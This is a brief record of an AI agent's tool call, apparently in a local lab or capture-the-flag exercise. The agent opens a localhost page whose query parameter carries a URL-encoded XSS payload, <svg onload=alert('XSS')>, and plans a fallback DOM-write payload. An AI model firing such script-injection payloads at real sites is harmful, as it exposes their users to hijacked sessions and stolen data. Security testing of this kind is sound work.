# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, success when alert dialog is auto-dismissed and page loads; if still timeout, fallback to non-blocking DOM write payload","directly_call_identifier":"browser_svg_alert_with_dialog_handling","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":30,"url":"http://127.0.0.1:32831/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E"}}
```

